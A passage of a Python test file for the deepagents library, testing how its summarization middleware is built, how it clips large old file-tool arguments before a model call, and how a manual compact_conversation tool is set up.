        model, backend = MagicMock(), MagicMock()
        model.profile = profile
        with patch(
            "deepagents.middleware.summarization.SummarizationMiddleware"
        ) as engine:
            _build_summarization_middleware(
                model=model, backend=backend, threshold=0.60
            )
        engine.assert_called_once_with(
            model=model,
            backend=backend,
            trigger=("tokens", 170000),
            keep=("messages", 6),
            trim_tokens_to_summarize=None,
            truncate_args_settings={
                "trigger": ("messages", 20),
                "keep": ("messages", 20),
            },
        )

    @pytest.mark.asyncio
    @pytest.mark.parametrize(
        "tool_name,arg_name", [("write_file", "content"), ("edit_file", "new_string")]
    )
    async def test_large_old_file_arguments_are_clipped_before_model_call(
        self, tmp_path, tool_name, arg_name
    ):
        """Restored argument truncation reclaims context before calling the model."""
        from deepagents.backends import FilesystemBackend
        from langchain.agents.middleware.types import ModelRequest, ModelResponse
        from langchain_core.language_models.fake_chat_models import (
            FakeMessagesListChatModel,
        )
        from langchain_core.messages import AIMessage, HumanMessage, ToolMessage

        model = FakeMessagesListChatModel(
            responses=[], profile={"max_input_tokens": 10000}
        )
        middleware = _build_summarization_middleware(
            model=model,
            backend=FilesystemBackend(root_dir=tmp_path, virtual_mode=True),
            threshold=0.75,
        )
        old_call = AIMessage(
            content="",
            tool_calls=[
                {
                    "name": tool_name,
                    "args": {"file_path": "/large.txt", arg_name: "x" * 40000},
                    "id": "old-file-call",
                }
            ],
        )
        recent = HumanMessage(content="Continue with the next task.")
        messages = [
            old_call,
            ToolMessage(content="Done", tool_call_id="old-file-call"),
            recent,
        ]
        handler = AsyncMock(
            return_value=ModelResponse(result=[AIMessage(content="OK")])
        )

        await middleware.awrap_model_call(
            ModelRequest(model=model, messages=messages, state={"messages": messages}),
            handler,
        )

        sent = handler.call_args.args[0].messages
        assert len(sent[0].tool_calls[0]["args"][arg_name]) < 40000
        assert sent[-1] == recent
        assert len(old_call.tool_calls[0]["args"][arg_name]) == 40000

    def test_model_without_profile_can_build_graph(self, tmp_path):
        """A custom model with no token profile must not break graph construction."""
        from deepagents import create_deep_agent
        from deepagents.backends import FilesystemBackend
        from langchain_core.language_models.fake_chat_models import (
            FakeMessagesListChatModel,
        )

        model = FakeMessagesListChatModel(responses=[])
        backend = FilesystemBackend(root_dir=tmp_path, virtual_mode=True)
        automatic = _build_summarization_middleware(
            model=model, backend=backend, threshold=0.60
        )
        manual = _build_summarization_tool_middleware(summarization=automatic)
        with patch("deepagents.graph.create_agent") as create:
            create_deep_agent(
                model=model, backend=backend, middleware=[automatic, manual]
            )
        assert automatic in create.call_args.kwargs["middleware"]
        assert manual in create.call_args.kwargs["middleware"]


class TestBuildSummarizationToolMiddlewareEdgeCases:
    """Test edge cases for _build_summarization_tool_middleware."""

    def test_missing_engine_returns_none(self):
        """Skip the manual tool when no summarization engine is available."""
        result = _build_summarization_tool_middleware(summarization=None)
        assert result is None

    def test_shared_engine_and_conversational_instruction(self):
        """Expose the shared engine with instructions for conversational requests."""
        engine = MagicMock()
        middleware = _build_summarization_tool_middleware(summarization=engine)
        assert middleware._summarization is engine
        assert [tool.name for tool in middleware.tools] == ["compact_conversation"]
        assert (
            "When the user asks to compact the conversation" in middleware.system_prompt
        )
        assert "call compact_conversation" in middleware.system_prompt
        assert "nothing to compact" in middleware.system_prompt

    def test_exception_during_creation_returns_none(self):
        """Optional tool construction failures must not prevent graph creation."""
        with patch(
            "deepagents.middleware.summarization.SummarizationToolMiddleware",
            side_effect=Exception("creation error"),
        ):
            result = _build_summarization_tool_middleware(summarization=MagicMock())
        assert result is None
